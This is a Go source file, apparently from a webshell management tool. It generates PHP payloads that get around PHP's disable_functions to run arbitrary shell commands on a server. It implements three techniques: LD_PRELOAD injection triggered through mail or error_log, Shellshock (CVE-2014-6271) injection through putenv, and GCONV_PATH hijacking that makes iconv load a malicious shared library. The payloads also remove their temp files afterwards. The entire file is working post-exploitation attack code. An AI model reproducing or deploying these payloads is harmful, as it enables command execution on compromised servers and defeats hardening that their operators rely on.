package bypass

import (
	"strings"
)

// ldPreloadTriggers 生成触发 sendmail 的代码。目标常单独禁用 mail，
// 所以默认把 error_log 放最前，并依次尝试其余入口；某个函数被禁用只会静默失败。
func ldPreloadTriggers(trigger string) string {
	order := []string{"error_log", "mail", "mb_send_mail", "imap_mail", "imagick"}
	if t := strings.ToLower(strings.TrimSpace(trigger)); t != "" {
		ordered := make([]string, 0, len(order))
		for _, k := range order {
			if k == t {
				ordered = append(ordered, k)
			}
		}
		for _, k := range order {
			if k != t {
				ordered = append(ordered, k)
			}
		}
		order = ordered
	}
	var sb strings.Builder
	for _, k := range order {
		switch k {
		case "error_log":
			sb.WriteString("if(__asp_f('error_log')){@error_log('a',1,'a@b.c');}")
		case "mail":
			sb.WriteString("if(__asp_f('mail')){@mail('a@b.c','a','a');}")
		case "mb_send_mail":
			sb.WriteString("if(__asp_f('mb_send_mail')){@mb_send_mail('a@b.c','a','a');}")
		case "imap_mail":
			sb.WriteString("if(__asp_f('imap_mail')){@imap_mail('a@b.c','a','a');}")
		case "imagick":
			sb.WriteString("if(class_exists('Imagick')){try{$im=new Imagick();$im->clear();}catch(Exception $e){}}")
		}
	}
	return sb.String()
}

// ldPreloadPayload 生成公开 bypass_disablefunc_via_LD_PRELOAD 约定的 payload：
// .so 从 EVIL_CMDLINE 读取命令并执行，PHP 通过 error_log/mail 等触发子进程加载 .so。
// 执行完命令后向输出文件追加成功标记，空输出命令也能与「触发失败」区分。
func ldPreloadPayload(soPath, trigger string) string {
	if strings.TrimSpace(soPath) == "" {
		return "echo 'NO_SO';"
	}
	soB64 := b64(soPath)
	return "$so=base64_decode('" + soB64 + "');" +
		"$td=__asp_f('sys_get_temp_dir')?@sys_get_temp_dir():'/tmp';" +
		phpTempPath("$td", "$o") +
		"$ok=($so!==''&&(!__asp_f('is_file')||@is_file($so)));" +
		"if(!$ok){echo 'NO_SO';}elseif($o===false){echo 'NO_TEMP';}else{" +
		"$pt='0';if(__asp_f('putenv')&&__asp_f('getenv')){@putenv('ASPARTAME_PT=1');if(@getenv('ASPARTAME_PT')==='1'){$pt='1';}@putenv('ASPARTAME_PT=');}" +
		"if($pt==='0'){echo 'NO_PUTENV';}else{" +
		"@putenv('LD_PRELOAD='.$so);" +
		"@putenv('EVIL_CMDLINE='.$c.' > '.$o.' 2>&1;printf " + ldPreloadOKMarker + " >> '.$o);" +
		ldPreloadTriggers(trigger) +
		"@putenv('LD_PRELOAD=');@putenv('EVIL_CMDLINE=');" +
		phpReadFile("$o", "$out") +
		"if($out===false){echo 'NO_TRIGGER';}else{" +
		"$p=strrpos($out,'" + ldPreloadOKMarker + "');" +
		"if($p===false){echo 'NO_TRIGGER';}else{echo substr($out,0,$p);}" +
		"}" +
		"if(__asp_f('unlink')){@unlink($o);}" +
		"}}"
}

// shellShockPayload 生成 CVE-2014-6271 利用：putenv 注入形如 "() { x; }; <cmd>"
// 的 bash 函数定义，再由 error_log/mail 触发 sendmail 链；/bin/sh 需指向存在漏洞的 bash。
// 命令输出与成功标记写入临时文件，触发失败时回显 NO_SHOCK。
func shellShockPayload(trigger string) string {
	return "$td=__asp_f('sys_get_temp_dir')?@sys_get_temp_dir():'/tmp';" +
		phpTempPath("$td", "$o") +
		"if($o===false){echo 'NO_TEMP';}else{" +
		"$pt='0';if(__asp_f('putenv')&&__asp_f('getenv')){@putenv('ASPARTAME_PT=1');if(@getenv('ASPARTAME_PT')==='1'){$pt='1';}@putenv('ASPARTAME_PT=');}" +
		"if($pt==='0'){echo 'NO_PUTENV';}else{" +
		"@putenv('PHP_LOL=() { x; }; '.$c.' > '.$o.' 2>&1;echo " + shockOKMarker + " >> '.$o);" +
		ldPreloadTriggers(trigger) +
		"@putenv('PHP_LOL=');" +
		phpReadFile("$o", "$out") +
		"if($out===false){echo 'NO_SHOCK';}else{" +
		"$p=strrpos($out,'" + shockOKMarker + "');" +
		"if($p===false){echo 'NO_SHOCK';}else{echo substr($out,0,$p);}}" +
		"if(__asp_f('unlink')){@unlink($o);}" +
		"}}"
}

// iconvPayload 生成 GCONV_PATH 劫持利用：把 gconv-modules 写入 .so 所在目录，
// 条目用「大量 ../ + 绝对路径」定位 .so（glibc 会补上 .so 后缀）。
// 恶意 .so 的构造函数读取 EVIL_CMDLINE 执行命令；用锁文件保证多次 dlopen 时命令只跑一次。
// methodID 只影响触发入口的优先级（iconv / iconv_strlen / php://filter）。
func iconvPayload(methodID, soPath string) string {
	soPath = strings.TrimSpace(soPath)
	if soPath == "" {
		return "echo 'NO_SO';"
	}
	rel := strings.Repeat("../", 40) + strings.TrimPrefix(strings.TrimSuffix(soPath, ".so"), "/")
	var triggers string
	filter := "$flt='php://filter/convert.iconv.'.$cs.'.UTF-8/resource=data://text/plain;base64,MQ==';" +
		"if(__asp_f('file_get_contents')){@file_get_contents($flt);}else{@fopen($flt,'r');}"
	switch methodID {
	case "m_iconv1":
		triggers = "if(__asp_f('iconv_strlen')){@iconv_strlen('1',$cs);}" +
			"elseif(__asp_f('iconv')){@iconv($cs,'UTF-8','1');}" +
			"elseif(__asp_f('file_get_contents')||__asp_f('fopen')){" + filter + "}"
	case "m_iconv2":
		triggers = "if(__asp_f('file_get_contents')||__asp_f('fopen')){" + filter + "}" +
			"elseif(__asp_f('iconv')){@iconv($cs,'UTF-8','1');}" +
			"elseif(__asp_f('iconv_strlen')){@iconv_strlen('1',$cs);}"
	default:
		triggers = "if(__asp_f('iconv')){@iconv($cs,'UTF-8','1');}" +
			"elseif(__asp_f('iconv_strlen')){@iconv_strlen('1',$cs);}" +
			"elseif(__asp_f('file_get_contents')||__asp_f('fopen')){" + filter + "}"
	}
	return "$so=base64_decode('" + b64(soPath) + "');" +
		"if($so===''||(__asp_f('is_file')&&!@is_file($so))){echo 'NO_SO';}else{" +
		"$d=@dirname($so);" +
		"$td=__asp_f('sys_get_temp_dir')?@sys_get_temp_dir():'/tmp';" +
		phpTempPath("$td", "$o") +
		"if($o===false){echo 'NO_TEMP';}else{" +
		"$pt='0';if(__asp_f('putenv')&&__asp_f('getenv')){@putenv('ASPARTAME_PT=1');if(@getenv('ASPARTAME_PT')==='1'){$pt='1';}@putenv('ASPARTAME_PT=');}" +
		"if($pt==='0'){echo 'NO_PUTENV';}else{" +
		"$cs='PAYLOAD'.(__asp_f('uniqid')?strtoupper(@uniqid()):'X');" +
		"$rel=base64_decode('" + b64(rel) + "');" +
		"$gc='module  '.$cs.'//  INTERNAL  '.$rel.'  2'.\"\\n\".'module  INTERNAL  '.$cs.'//  '.$rel.'  2'.\"\\n\";" +
		phpWriteFile("$d.'/gconv-modules'", "$gc") +
		"$g=$o.'.l';" +
		"@putenv('GCONV_PATH='.$d);" +
		"@putenv('EVIL_CMDLINE=if [ ! -f '.$g.' ]; then : > '.$g.'; '.$c.' > '.$o.' 2>&1; fi;echo " + iconvOKMarker + " >> '.$o);" +
		triggers +
		"@putenv('GCONV_PATH=');@putenv('EVIL_CMDLINE=');" +
		phpReadFile("$o", "$out") +
		"if($out===false){echo 'NO_ICONV';}else{" +
		"$p=strrpos($out,'" + iconvOKMarker + "');" +
		"if($p===false){echo 'NO_ICONV_TRIGGER';}else{echo substr($out,0,$p);}}" +
		"if(__asp_f('unlink')){@unlink($o);@unlink($g);}" +
		"}}}"
}
